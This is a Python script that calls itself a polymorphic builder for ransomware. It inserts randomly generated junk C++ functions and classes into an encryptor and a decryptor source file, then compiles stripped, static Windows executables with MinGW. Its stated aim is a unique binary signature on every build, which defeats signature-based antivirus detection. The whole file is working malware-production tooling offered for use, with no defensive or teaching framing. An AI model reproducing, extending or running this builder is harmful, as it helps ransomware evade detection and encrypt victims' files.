#!/usr/bin/env python3
"""
Polymorphic Builder - Generates unique executable on each compilation
This script adds junk code and random functions to change the binary signature
"""

import random
import string
import subprocess
import sys
import os
from datetime import datetime

def generate_random_identifier(length=12):
    """Generate a random C++ identifier"""
    first_char = random.choice(string.ascii_letters + '_')
    rest = ''.join(random.choices(string.ascii_letters + string.digits + '_', k=length-1))
    return first_char + rest

def generate_junk_function():
    """Generate a random junk function that does nothing useful"""
    func_name = generate_random_identifier()
    param_count = random.randint(0, 3)
    params = []
    
    for i in range(param_count):
        param_type = random.choice(['int', 'double', 'float', 'char'])
        param_name = generate_random_identifier(8)
        params.append(f"{param_type} {param_name}")
    
    param_str = ', '.join(params) if params else 'void'
    
    # Generate random operations
    operations = []
    var_count = random.randint(2, 6)
    vars = []
    
    for i in range(var_count):
        var_type = random.choice(['int', 'double', 'unsigned int', 'long'])
        var_name = generate_random_identifier(8)
        var_value = random.randint(1, 1000)
        operations.append(f"    {var_type} {var_name} = {var_value};")
        vars.append(var_name)
    
    # Add random calculations
    for i in range(random.randint(3, 10)):
        if len(vars) >= 2:
            var1 = random.choice(vars)
            var2 = random.choice(vars)
            op = random.choice(['+', '-', '*', '/', '%', '&', '|', '^'])
            if op in ['/', '%']:
                operations.append(f"    if({var2} != 0) {{ {var1} = {var1} {op} {var2}; }}")
            else:
                operations.append(f"    {var1} = {var1} {op} {var2};")
    
    # Add loops
    loop_count = random.randint(1, 3)
    for i in range(loop_count):
        loop_var = generate_random_identifier(6)
        loop_max = random.randint(10, 100)
        loop_body_var = random.choice(vars) if vars else 'temp'
        operations.append(f"    for(int {loop_var} = 0; {loop_var} < {loop_max}; {loop_var}++) {{")
        operations.append(f"        {loop_body_var} += {loop_var} * {random.randint(1, 10)};")
        operations.append(f"    }}")
    
    # Add conditional statements
    if len(vars) >= 2:
        var1 = random.choice(vars)
        var2 = random.choice(vars)
        operations.append(f"    if({var1} > {var2}) {{")
        operations.append(f"        {var1} = {var1} - {var2};")
        operations.append(f"    }} else {{")
        operations.append(f"        {var2} = {var2} + {var1};")
        operations.append(f"    }}")
    
    operations_str = '\n'.join(operations)
    
    return f"""
// Junk function {random.randint(10000, 99999)}
void {func_name}({param_str}) {{
{operations_str}
}}
"""

def generate_junk_class():
    """Generate a random junk class"""
    class_name = generate_random_identifier(10)
    member_count = random.randint(2, 5)
    members = []
    
    for i in range(member_count):
        member_type = random.choice(['int', 'double', 'float', 'char', 'bool', 'std::string'])
        member_name = generate_random_identifier(8)
        members.append(f"    {member_type} {member_name};")
    
    methods = []
    for i in range(random.randint(1, 3)):
        method_name = generate_random_identifier(10)
        methods.append(f"""
    void {method_name}() {{
        int temp = {random.randint(1, 1000)};
        for(int i = 0; i < {random.randint(10, 50)}; i++) {{
            temp += i * {random.randint(1, 5)};
        }}
    }}""")
    
    members_str = '\n'.join(members)
    methods_str = '\n'.join(methods)
    
    return f"""
// Junk class {random.randint(10000, 99999)}
class {class_name} {{
public:
{members_str}
{methods_str}
}};
"""

def inject_junk_code(source_file, output_file):
    """Inject junk code into the source file"""
    print(f"[*] Reading source file: {source_file}")
    
    with open(source_file, 'r', encoding='utf-8') as f:
        content = f.read()
    
    # Generate junk code
    junk_count = random.randint(8, 15)
    junk_code = []
    
    junk_code.append("// ========== POLYMORPHIC JUNK CODE ==========")
    junk_code.append(f"// Generated: {datetime.now().isoformat()}")
    junk_code.append(f"// Build ID: {generate_random_identifier(16)}")
    junk_code.append("")
    
    for i in range(junk_count):
        if random.random() < 0.7:
            junk_code.append(generate_junk_function())
        else:
            junk_code.append(generate_junk_class())
    
    junk_code.append("// ========== END JUNK CODE ==========\n")
    
    # Find insertion point (after includes, before main functionality)
    lines = content.split('\n')
    insertion_point = 0
    
    for i, line in enumerate(lines):
        if '#include' in line or '#pragma' in line:
            insertion_point = i + 1
    
    # Insert after last include
    for i in range(insertion_point, len(lines)):
        if not lines[i].strip().startswith('#') and lines[i].strip():
            insertion_point = i
            break
    
    # Inject junk code
    lines.insert(insertion_point, '\n'.join(junk_code))
    modified_content = '\n'.join(lines)
    
    # Write to output file
    with open(output_file, 'w', encoding='utf-8') as f:
        f.write(modified_content)
    
    print(f"[+] Injected {junk_count} junk code blocks")
    print(f"[+] Modified source written to: {output_file}")

def compile_windows(source_files, output_exe):
    """Compile for Windows using MinGW"""
    print(f"\n[*] Compiling {output_exe}...")
    
    cmd = [
        'x86_64-w64-mingw32-g++',
        '-O2',
        '-s',
        '-static',
        '-std=c++11',
        *source_files,
        '-o', output_exe,
        '-ladvapi32',
        '-lcrypt32',
        '-lshlwapi'
    ]
    
    print(f"[*] Command: {' '.join(cmd)}")
    
    try:
        result = subprocess.run(cmd, capture_output=True, text=True)
        
        if result.returncode == 0:
            print(f"[+] Successfully compiled: {output_exe}")
            if os.path.exists(output_exe):
                size = os.path.getsize(output_exe)
                print(f"[+] File size: {size:,} bytes")
            return True
        else:
            print(f"[-] Compilation failed!")
            print(f"STDERR: {result.stderr}")
            return False
    except FileNotFoundError:
        print("[-] MinGW compiler not found!")
        print("[-] Install with: sudo apt-get install mingw-w64")
        return False

def main():
    print("=" * 60)
    print("  POLYMORPHIC BUILDER")
    print("  Generates unique ransomware binary on each compilation")
    print("=" * 60)
    
    # Create temp directory for modified sources
    temp_dir = "temp_polymorphic"
    os.makedirs(temp_dir, exist_ok=True)
    
    # Process encryptor
    print("\n[1] Processing encryptor.cpp...")
    inject_junk_code("src/encryptor.cpp", f"{temp_dir}/encryptor_poly.cpp")
    
    # Process decryptor
    print("\n[2] Processing decryptor.cpp...")
    inject_junk_code("src/decryptor.cpp", f"{temp_dir}/decryptor_poly.cpp")
    
    # Generate unique build ID
    build_id = generate_random_identifier(8)
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    
    # Compile encryptor
    print("\n[3] Compiling polymorphic encryptor...")
    encryptor_exe = f"encryptor_{build_id}.exe"
    if not compile_windows([f"{temp_dir}/encryptor_poly.cpp", "src/crypto_utils.cpp"], encryptor_exe):
        print("[-] Failed to compile encryptor!")
        return 1
    
    # Compile decryptor
    print("\n[4] Compiling polymorphic decryptor...")
    decryptor_exe = f"decryptor_{build_id}.exe"
    if not compile_windows([f"{temp_dir}/decryptor_poly.cpp", "src/crypto_utils.cpp"], decryptor_exe):
        print("[-] Failed to compile decryptor!")
        return 1
    
    print("\n" + "=" * 60)
    print("  BUILD SUCCESSFUL!")
    print("=" * 60)
    print(f"  Encryptor: {encryptor_exe}")
    print(f"  Decryptor: {decryptor_exe}")
    print(f"  Build ID: {build_id}")
    print(f"  Timestamp: {timestamp}")
    print("=" * 60)
    
    # Save build info
    with open("build_info.txt", "a") as f:
        f.write(f"\n{timestamp} | {build_id} | {encryptor_exe} | {decryptor_exe}\n")
    
    print("\n[+] Build info saved to build_info.txt")
    print("[+] Each compilation generates a unique binary signature!")
    
    return 0

if __name__ == "__main__":
    sys.exit(main())
